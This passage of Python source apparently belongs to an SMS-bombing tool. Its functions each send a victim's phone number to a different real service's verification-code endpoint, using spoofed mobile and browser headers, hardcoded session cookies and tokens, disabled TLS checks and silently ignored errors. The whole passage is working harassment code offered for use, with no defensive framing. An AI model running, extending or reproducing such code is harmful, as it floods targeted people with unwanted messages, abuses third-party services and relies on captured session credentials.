    v11 = 'https://cgzd.hejihua.com/api/sso/sso/sendVerificationCode/v1'
    v12 = {'Host': 'cgzd.hejihua.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9', 'X-APP-SOURCE': 'app'}
    v14 = {'phoneNum': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_155(phone):
    v11 = 'http://183.62.135.193:806/api/cynouser/send'
    v12 = {'user-agent': 'Dart/3.8 (dart:io)', 'content-type': 'application/json; charset=UTF-8', 'accept-encoding': 'gzip', 'host': '183.62.135.193:806'}
    v15 = {'phone': phone, 'scene': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_156(phone):
    v11 = 'https://api.saxdashi.com/User/sendWxMsg'
    v12 = {'accept': 'application/json, text/plain, */*', 'Host': 'api.saxdashi.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'PHPSESSID=8209a2b7100b1ad5fc9a21f81d195131', 'User-Agent': 'okhttp/4.12.0'}
    v24 = {'sign': (None, ''), '_t': (None, '1789633404'), 'plat': (None, 'android'), 'uid': (None, '0'), 'user_id': (None, '0'), 'version': (None, '9.0.0'), 'phone': (None, phone)}
    try:
        requests.post(v11, files=v24, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_157(phone):
    v11 = 'http://app.xinxiniupi.com:9003/xiniupi-boot/wx/user/sendCode'
    v12 = {'user-agent': 'Dart/3.11 (dart:io)', 'accept-encoding': 'gzip', 'host': 'app.xinxiniupi.com:9003', 'app-language': 'chinese', 'content-type': 'application/json', 'app-token': ''}
    v14 = {'internationalCode': '+86', 'phone': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_158(phone):
    v11 = f'https://center.bd36524.com/api/admin/mobile/registerCode/{phone}'
    v12 = {'Host': 'center.bd36524.com', 'Connection': 'keep-alive', 'Authorization': 'Bearer', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Accept': '*/*', 'X-Requested-With': 'uni.UNI63B515B', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://center.bd36524.com/app/?t=10.10.363&app=1', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_159(phone):
    v11 = 'https://app.chunnian.com/v1/console/upms/user/get_verification_code'
    v12 = {'BaseUrlName': 'WEB_SERVICE_URL', 'Connection': 'keep-alive', 'accept-language': 'zh-CN', 'Accept': '*/*', 'Authorization': 'Bearer', 'X-AccessToken': '', 'X-RefreshToken': '', 'X-ClientId': 'APP', 'X-VSE-Token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'app.chunnian.com', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.0'}
    v15 = {'clientType': 'APP', 'receiver': phone, 'sendBy': 'PHONE', 'type': 'LOGIN'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_160(phone):
    v11 = 'https://taasstore.dbn.cn/api/buyer/basic/member/login/sendLoginSms'
    v12 = {'systemId': '31', 'Cache-Control': 'no-cache', 'Accept': 'application/json, text/plain, */*', 'Referer': 'https://taasstore.dbn.cn', 'source': 'talent', 'signToken': '3336B7C506C31634', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'taasstore.dbn.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'JSESSIONID=3749DF8945E048647C5861B7475043C6'}
    v15 = {'loginName': phone, 'systemId': '31'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_161(phone):
    v11 = f'https://fanji.nxm.fjctrlwdt.com/prod-api/sms/send?phone={phone}&prefix=86'
    v12 = {'did': '205cb97dbcc2e3855b350d57b116eec29', 'language': 'zh-CN', 'Host': 'fanji.nxm.fjctrlwdt.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.0.0-alpha.2'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_162(phone):
    v11 = 'http://app.astrocyte-tech.com:81/verify'
    v12 = {'X-AUTH-TOKEN': '', 'clientVersion': '4.5.2', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded;charset=utf-8', 'Host': 'app.astrocyte-tech.com:81', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'send_type': '1', 'verify_type': '4'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_163(phone):
    v11 = 'https://ykt.kelas.cn/driver-api/login/send-sms'
    v12 = {'Authorization': 'Bearer', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'ykt.kelas.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone_number': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_164(phone):
    v11 = f'http://app.sc959.cn/rest/user/verify/code?mobile={phone}'
    v12 = {'Content-Type': 'application/json;charset=UTF-8', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'app.sc959.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_165(phone):
    v11 = 'https://as.sdwyjob.com/api/v1/auth/sms'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Accept': 'application/json, text/plain, */*', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Authorization': 'Bearer undefined', 'sec-ch-ua-platform': '"Android"', 'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138", "Android WebView";v="138"', 'sec-ch-ua-mobile': '?1', 'appType': 'wyjob', 'x-appVersion': '1.0.1', 'x-os': 'Android', 'Origin': 'http://localhost', 'X-Requested-With': 'com.sudaotech.awyjz', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'http://localhost/', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    v15 = {'mobile': phone, 'reviewer': 'false'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_166(phone):
    v11 = 'https://zevwozdp9i.execute-api.cn-north-1.amazonaws.com.cn/prod/oauth/'
    v12 = {'User-Agent': 'okhttp/4.9.3', 'Accept-Encoding': 'gzip', 'token': 'null', 'region': 'null', 'systemid': 'android_d8dfc57ecbf8dc3c', 'content-type': 'application/json; charset=UTF-8'}
    v15 = {'header': {'account': phone, 'app_name': 'SilverStar', 'app_version': '1.2.6.2405101731', 'calling_code': '0086', 'client_id': 'yugong_app', 'language': 'zh', 'terminal': 'OnePlus_PJE110_PJE110'}, 'payload': {'intent': 'register', 'opt': 'get_verify_code'}}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_167(phone):
    import time
    v11 = 'https://rider.tengyueda.net/rider/login/sms'
    v12 = {'User-Agent': 'Dart/3.3 (dart:io)', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'app_brand': 'OnePlus', 'app_longitude': '0.0', 'app_model': 'PJE110', 'app_time': str(int(time.time())), 'app_release': '16', 'app_code': '92', 'app_latitude': '0.0', 'app_uuid': 'TP1A.220905.001', 'app_token': '', 'app_system': '1'}
    v15 = {'phone': phone, 'pub_device_system': 1, 'pub_device_model': 'PJE110', 'pub_device_release': '16', 'pub_device_brand': 'OnePlus', 'pub_device_uuid': 'TP1A.220905.001', 'pub_app_code': 92, 'pub_area_geo': 0, 'pub_area_name': '', 'pub_city_geo': 0, 'pub_city_name': '', 'pub_longitude': 0.0, 'pub_latitude': 0.0, 'pub_token': '', 'pub_type': 0, 'type': 0}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_168(phone):
    v11 = f'https://bsitefront.nanyangfangchanwang.com/v1/website/user/login/verificationCode/{phone}'
    v12 = {'User-Agent': 'okhttp/4.11.0', 'Accept-Encoding': 'gzip', 'cityid': '7', 'miniappcode': '1', 'terminal': 'app-android', 'cid': 'be3dcdb4-1f08-3d60-b388-775091ff04e9', 'equipment': 'eyJicmFuZCI6Ik9uZVBsdXMiLCJkZXZpY2VfaWQiOiJiZTNkY2RiNC0xZjA4LTNkNjAtYjM4OC03NzUwOTFmZjA0ZTkiLCJtb2RlbCI6IlBKRTExMCIsInN5c3RlbSI6ImFuZHJvaWQiLCJzeXN0ZW1fdmVyc2lvbiI6IjE2In0=', 'agentid': '0', 'app_version': '3.6.50'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_169(phone):
    v11 = 'https://api.qsmoto.com/sys/app/auth/sms-code'
    v12 = {'MN-OsVersion': '14', 'MN-Source': 'App', 'MN-DeviceModel': 'iPA2375', 'MN-OsName': 'android', 'MN-Device': 'vivo', 'MN-Version': '2.0.0', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'api.qsmoto.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_170(phone):
    v11 = 'https://admin.lanchengservice.com/xhy-user-gateway/user/sendMsg'
    v12 = {'Content-Type': 'application/json; charset=UTF-8', 'Host': 'admin.lanchengservice.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.6', 'trackId': '34b87ce1-95e3-4950-9baf-a31be4aae7f2', 'fromApp': 'app', 'sign': '35958c96c62e292f13e98447c663b6b5f0941ee7a678c9f3fc316f6b9a739a8f', 'regionId': '-1', 'lat': '', 'lng': '', 'sessionId': '', 'version': '146', 'timestamp': '1790039185', 'loginDevice': 'iPA2375'}
    v15 = {'messageType': '1', 'smsTypeEnum': 'SMS_TYPE_1', 'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_171(phone):
    v11 = 'https://tongguiapi.jyp.com/api/v1/send-sms'
    v12 = {'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjE3OTI2MzUyNDYsImlhdCI6MTc5MDA0MzI0NiwicGhvbmUiOiJndWVzdCIsInVzZXJfaWQiOjM2NjJ9.09U7upJ-9G9j5vTwJfvTpjPzPRdiMqg3Xm6wCNUM3Rk', 'X-Requested-With': 'XMLHttpRequest', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'tongguiapi.jyp.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'app_type': 'tonggui', 'channel': 'vivo', 'timestrap': '1790043260', 'platform': 'android', 'version': 'v1.0.0', 'device': 'tonggui1a0c6e44fc83539376534', 'sign': 'fef6079dc9e3210bb9579c1a9199bcd1'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, params=v14, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_172(phone):
    v11 = 'https://api-app.jixiangedus.com/userApi/app/user/sendVerificationCode'
    v12 = {'appInfo': 'appName=%E6%AD%A3%E5%90%88%E7%9F%A5%E8%A1%8C&bundleId=com.zz.zhenghezx&versionName=1.0.0&versionCode=1&osType=Android&uid=11438&device=iPA2375&osVersion=14', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'api-app.jixiangedus.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.11.0'}
    v15 = {'mobile': phone, 'nationCode': '86', 'type': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_173(phone):
    v11 = 'https://api-applet.zhiliaobiaoxun.com/index/getSmsCode'
    v12 = {'Auth-Token': '', 'platform': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8', 'Host': 'api-applet.zhiliaobiaoxun.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone, 'type': '1'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_174(phone):
    v11 = 'https://tuini-api-ex.kuaizi.co/koc-biz/koc/v1/auth/sms'
    v12 = {'Accept-Encoding': 'br,gzip', 'Platform': 'pub-tuiniapp', 'Kz-Api-Sign': 'bba2f5c38586c7248cfdc4b4ab76f7fcadff6e96393ab86d7aa8c0b43fbabcca', 'App-Id': 'tuny_app', 'Timestamp': '1790045052730', 'Device-Id': '922a32593a3726b8', 'versionName': '1.8.5', 'versionCode': '2026091714', 'model': 'iPA2375', 'SDKVersionName': '14', 'Manufacturer': 'vivo', 'os': 'android', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'tuini-api-ex.kuaizi.co', 'Connection': 'Keep-Alive', 'User-Agent': 'okhttp/4.12.0'}
    v15 = {'phone': phone, 'portal': 'koc', 'client_type': 2}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_175(phone):
    v11 = 'http://api.nbminstar.cn/app/auth/code/send'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.nbminstar.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_176(phone):
    v11 = 'https://api.hanvon.com/aishoot/api/user/getverifycode'
    v12 = {'Content-Type': 'application/json', 'Host': 'api.hanvon.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.1'}
    v15 = {'userName': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_177(phone):
    v11 = 'https://www.mxstc.com/numerology-gateway/numerology/oauth/sms/code'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'www.mxstc.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'sl-session=d0JJVMBalWqctFhn/ieJmw=='}
    v15 = {'type': 1, 'phoneNumber': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_178(phone):
    v11 = 'http://lz.lcnye.com/carSale/system/sms/send/json'
    v12 = {'Content-Type': 'application/json', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'lz.lcnye.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'phone': phone, 'type': '1'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_179(phone):
    v11 = 'https://prod-api.shineray-motors.com/prod-api/auth/sendCaptchaCode'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app shineraycar.ownerapp (Immersed/28.0) Html5Plus/1.0', 'Host': 'prod-api.shineray-motors.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'phonenumber': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_180(phone):
    v11 = 'https://investingov.com/user/getCode.html'
    v12 = {'Host': 'investingov.com', 'sec-ch-ua-platform': '"Windows"', 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'Accept': '*/*', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://investingov.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://investingov.com/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'Cookie': 'think_lang=zh-tw; PHPSESSID=2d53b3adee4b1bb00cb1f0def84ec1f3; thinkphp_show_page_trace=0|0; Hm_lvt_a11233d083d8bb308e94681fb87df65d=1791258066; Hm_lpvt_a11233d083d8bb308e94681fb87df65d=1791258066; HMACCOUNT=0B6E4680703B818E', 'priority': 'u=1, i'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_181(phone):
    v11 = 'https://iam.jinbizhihui.com/esc-sso/api/v3/sms/send'
    v12 = {'host': 'iam.jinbizhihui.com', 'language': 'zh-CN', 'sec-ch-ua-platform': '"Windows"', 'accept-language': 'zh-CN', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'browserid': 'wC56opdioXwGeCqPKl2iIoOMtUBTQ2kqOZtsMnR/7FTy70lkdca0v/OmO2snLn9j', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': 'application/json, text/plain, */*', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://iam.jinbizhihui.com/esc-sso/login/page', 'accept-encoding': 'gzip, deflate, br, zstd', 'cookie': 'ssoBrowserId=6d6f86a185a940dcad42031b0b1dc22c; tgw_l7_route=2aa0891c5e05afa2741897fbde9469ca; pg-rl=7d7857b998e502c9a125b49719cdbc52d048a5806fe3d32896165db67ba980e2fb02b3575bc1c659fd365c8eaf061a34; browserId=wC56opdioXwGeCqPKl2iIoOMtUBTQ2kqOZtsMnR%2F7FTy70lkdca0v%2FOmO2snLn9j', 'priority': 'u=1, i'}
    v14 = {'username': phone, '_': '1791175052869'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_182(phone):
    v11 = 'https://47.97.167.85/auth/get-sms-code'
    v12 = {'host': '47.97.167.85', 'sec-ch-ua-platform': '"Windows"', 'x-csrf-token': 'yUtjQq2TVg5YfXy0c1G7QSI9mZz2HdeHtrjzfNLk', 'x-requested-with': 'XMLHttpRequest', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': 'application/json, text/javascript, */*; q=0.01', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://47.97.167.85/admin/auth/login', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'cookie': 'laravel_test_session=wdi7usQoqWDIT28got8VO0JW2s4P76CcGhGAj570', 'priority': 'u=1, i'}
    v14 = {'phone': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_183(phone):
    v11 = 'https://sso-p.asia.4px.com/computerLogin/mobile/dynamic'
    v12 = {'host': 'sso-p.asia.4px.com', 'sec-ch-ua-platform': '"Windows"', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'x-requested-with': 'XMLHttpRequest', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': 'application/json, text/javascript, */*; q=0.01', 'content-type': 'application/json', 'bx-v': '2.5.37', 'origin': 'https://sso-p.asia.4px.com', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://sso-p.asia.4px.com/login', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'cookie': 'SESSION=aa1ace7f-48c8-4fbd-a2e7-a37d16f1881b; xlly_s=1; loginTypeIndexName=0; tfstk=g0arn848JaQzXEWg_50FgW7Kn4u-82W1LyMItWVnNYDoFYwUuWHfwUZ52ol097m3P4N736y0B7iQ8WLEtW2dwv1Rc7F-J2X1CO__w7QqiHk_80xDofND-LYlcqfkL5flCN__Zeqff-B_AtXVoXhn-bmntqfqOf0ntU2nnmci1L0n-JfqoXhyqpcoqmcm1xDn-023islKnb0n-JVcgXh-A7VHufil7Wa49Mp0T0kgZx8a6rcltA7tEe2zojmz-7Dqcmaqa0kiAK9J2z2btza-DgKSJSZaLk2Gh3MubfyqfuWwzRy-t-c0F6tKgkP3W4nk9eeZzJogrmRH850oeql0S6tthrk7Kzoc1FoIoPiirosAFDgr_J48UB83ISN_ymUFQKDLVf3mTyCMYvoh4dpKiS-UJuJHY0cxgA1VgqlcULLJhytwvHnmWjk1Nbtpv0cxgA1VgHKKmxhqC_G5.; isg=BFlZds4GVwuMswufwI4iawFvaEUz5k2YnQHA-HsOfAD_gnwUwjAqaRrUgE70OuXQ', 'priority': 'u=1, i'}
    v14 = {'_bx-v': '2.5.37'}
    v15 = {'username': phone, 'tenantCode': '4PX'}
    try:
        requests.post(v11, params=v14, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_184(phone):
    v11 = 'https://api.5aww.com/v1/phone/code'
    v12 = {'Host': 'api.5aww.com', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Windows"', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'Accept': '*/*', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'Content-Type': 'application/json', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://www.5azj.com', 'Sec-Fetch-Site': 'cross-site', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://www.5azj.com/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_185(phone):
    v11 = 'https://server.pharnexcloud.com/external/authenticate/verification_codes'
    v12 = {'host': 'server.pharnexcloud.com', 'sec-ch-ua-platform': '"Windows"', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': '*/*', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'sec-ch-ua-mobile': '?0', 'origin': 'https://open.bcpmdata.com', 'sec-fetch-site': 'cross-site', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://open.bcpmdata.com/', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'priority': 'u=1, i'}
    v15 = {'phone': phone, 'scope': 'safe_verify'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_186(phone):
    v11 = 'https://112.124.44.146/api/login/sms-code'
    v12 = {'Host': '112.124.44.146', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Windows"', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'Content-Type': 'application/json', 'sec-ch-ua-mobile': '?0', 'Accept': '*/*', 'Origin': 'https://112.124.44.146', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://112.124.44.146/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_198(phone):
    v11 = 'https://www.lt95.com/xhminiapp/sms/send'
    v12 = {'Host': 'api.lt95.com', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; V2231A Build/BP2A.250605.031.A3; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/150.0.7871.181 Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/38.0)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'storeid': '91000043', 'platform': 'H5', 'Cookie': 'server_session_9709625b=430417e86e15dde1ecfe55d504e33fe5'}
    v15 = {'mobile': phone, 'event': 'changepwd'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_188(phone):
    v11 = 'https://www.panda-home.com/Common/SendMsg'
